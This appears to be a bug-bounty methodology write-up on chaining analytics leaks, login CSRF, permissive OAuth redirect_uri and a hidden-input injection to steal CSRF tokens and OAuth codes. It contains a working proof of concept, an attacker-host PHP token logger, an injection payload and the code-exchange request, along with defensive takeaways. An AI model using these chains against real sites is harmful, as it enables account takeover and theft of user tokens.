# Token Theft via Analytics Tracking, Login CSRF + Referrer Leak Chain, and Hidden Input Image Loading

## Overview

Three distinct techniques for stealing sensitive tokens (CSRF tokens, OAuth authorization codes) by chaining individually low-severity bugs into high-impact ATO chains.

1. **Analytics token exfiltration**: CSRF token exposed as URL GET parameter collected by third-party analytics (e.g., Google Analytics). Attacker who can inject custom tracking code on same page receives token in their analytics dashboard.

2. **Login CSRF + OAuth redirect_uri + referrer leak chain**: Login CSRF on OAuth relying party + permissive `redirect_uri` (accepting any path under domain) + attacker-controllable resource URL creates chain: force victim into attacker's account context → initiate OAuth with redirect to page loading attacker's image → OAuth code arrives in URL → image request sends code to attacker's server via `Referer` header.

3. **Hidden input `type=image src` injection (Chrome-specific)**: Attribute injection inside hidden `<input>` field, injecting `type=image src=https://attacker.example.com/log` causes Chrome to load URL. If OAuth code appears in page URL, it leaks via `Referer` header.

## Indicators of Vulnerability

- CSRF tokens or OAuth codes appear as GET parameters in page URLs
- App allows custom analytics tracking code injection on pages where sensitive tokens appear in URLs
- Login endpoint lacks CSRF protection
- OAuth `redirect_uri` validation accepts wildcard paths rather than exact callback URLs
- App allows setting resource URLs to attacker-controlled hosts (product images, avatars, webhook URLs)
- User-controlled input reflected inside HTML `<input>` attribute values without stripping injection characters
- OAuth flows place authorization codes in URL parameters that persist in `Referer` header on subsequent navigations

## Exploitation Methodology

### Technique 1 — Analytics-Based CSRF Token Exfiltration

1. Identify pages where CSRF tokens appear as GET parameters (e.g., `/page?authenticity_token=XYZ`).
2. Determine if app allows custom analytics tracking code injection on same page.
3. Add attacker-controlled analytics tracking ID.
4. When victim visits page, analytics platform collects full URL incl. CSRF token.
5. Retrieve token from analytics dashboard + use to forge authenticated CSRF-protected requests.

### Technique 2 — Login CSRF + Permissive redirect_uri + Referrer Leak

1. Identify login endpoint w/ no CSRF protection.
2. Find OAuth flow where `redirect_uri` accepts any path under domain.
3. Identify page on OAuth relying party loading resource from attacker-controllable URL.
4. Set attacker-controlled resource URL to PHP logging script on attacker's server.
5. Chain: Login CSRF into attacker's account → OAuth initiation w/ `redirect_uri` pointing to image-loading page → victim browser follows redirect + receives OAuth code in URL → page loads attacker's resource → `Referer` header contains OAuth code.
6. Capture code from server log + exchange for access token.

### Technique 3 — Hidden Input type=image Attribute Injection (Chrome)

1. Identify `<input type="hidden">` field where user-controlled data reflected as attribute value w/o proper escaping.
2. Inject `type=image src=https://attacker.example.com/log` as additional attributes.
3. Chrome loads `src` URL even when field's declared type is `hidden`.
4. If OAuth authorization code appears in page URL, sent to attacker's server via `Referer` header.

## Example Requests and Responses

### Technique 2 — Full Chain HTML PoC

```html
<!-- Step 1: Login CSRF into attacker's account on target platform -->
<iframe src='data:text/html,<form action="https://target.example.com/admin/auth/login" method="post">
<input name="login" value="attacker@attacker.example.com">
<input name="password" value="attacker_password">
</form><script>document.forms[0].submit()</script>'></iframe>

<script>
window.onload = function () {
  // Step 2: Login CSRF into attacker's account on OAuth relying party
  setTimeout(function() {
    document.getElementById("csrf").innerHTML =
      "<iframe src='https://target.example.com/users/auth/oauth?shop=attacker-store.target.example.com'></iframe>";
  }, 5000);

  // Step 3: Redirect to OAuth provider with redirect_uri pointing to page loading attacker's image
  setTimeout(function() {
    window.open('https://oauth-provider.example.com/dialog/oauth?client_id=APP_ID'
      + '&redirect_uri=https%3A%2F%2Ftarget.example.com%2Fpage-with-product-image'
      // redirect_uri accepts any path — attacker chooses page loading their image
      + '&response_type=code&scope=email');
    // → OAuth provider redirects to:
    // https://target.example.com/page-with-product-image?code=AUTHORIZATION_CODE
    // → Page loads product image from attacker's server:
    // GET https://attacker.example.com/log.php
    // Referer: https://target.example.com/page-with-product-image?code=AUTHORIZATION_CODE
  }, 10000);
}
</script>
<div id="csrf"></div>
```

### Attacker's PHP Logging Script

```php
<?php
// log_token.php — hosted on attacker server, registered as product image URL
header("Access-Control-Allow-Origin: *");
$referrer = $_SERVER['HTTP_REFERER'];
$token = substr($referrer, strpos($referrer, "=") + 1);
$fp = fopen('tokens.log', 'w');
fwrite($fp, $token . "\n");
fclose($fp);
header("Content-Type: image/gif");
echo base64_decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"); // 1x1 GIF
?>
```

### Technique 3 — Hidden Input Attribute Injection

```html
<!-- Vulnerable rendered HTML (before injection): -->
<input type="hidden" name="foo" value="USER_INPUT">

<!-- Attacker-controlled input value: -->
x" type=image src=https://attacker.example.com/log.php x

<!-- Resulting HTML after injection: -->
<input type="hidden" name="foo" value="x" type=image src=https://attacker.example.com/log.php x">

<!-- Chrome: loads src URL even though declared type was "hidden"
     Page URL ?code=AUTHORIZATION_CODE → Referer header contains code -->

<!-- Firefox: does NOT load src on hidden inputs — Chrome-specific only -->
```

### OAuth Code Exchange After Token Theft

```http
POST /oauth/token HTTP/1.1
Host: oauth-provider.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code
&code=<stolen_authorization_code>
&redirect_uri=https://target.example.com/page-with-product-image
&client_id=APP_ID
&client_secret=APP_SECRET
```

## Validation and Impact Demonstration

- **Technique 1**: Show victim's CSRF token appearing in attacker's analytics dashboard after victim visits vulnerable page.
- **Technique 2**: Capture OAuth code in `tokens.log` on attacker's server; exchange for access token; show authenticated API access to victim's account.
- **Technique 3**: Confirm `Referer` header arrives containing OAuth code; exchange code for access token.
- Demonstrate that each individual bug (Login CSRF, permissive redirect_uri, attacker-controlled image URL) is low/informational severity in isolation, but chain yields ATO.

## Key Takeaways

- CSRF tokens must never appear in GET parameters — belong in POST bodies, request headers, or cookies.
- Third-party analytics platforms collecting full page URLs are token exfiltration vectors when sensitive parameters appear in URLs.
- Login CSRF, often dismissed as low severity, is critical building block for OAuth token theft chains.
- OAuth `redirect_uri` must be validated against exact allowlist of callback URLs, not prefix or wildcard.
- Attacker-controllable resource URLs loaded on pages receiving OAuth codes create Referer-based exfiltration channels.
- Chrome loads `src` on `<input type=image>` even when field's declared type was originally `hidden` and `type=image` was injected — Firefox does not.
- `Referrer-Policy: no-referrer` or `Referrer-Policy: origin` headers prevent Referer-based token leakage — check for their presence when testing OAuth flows.
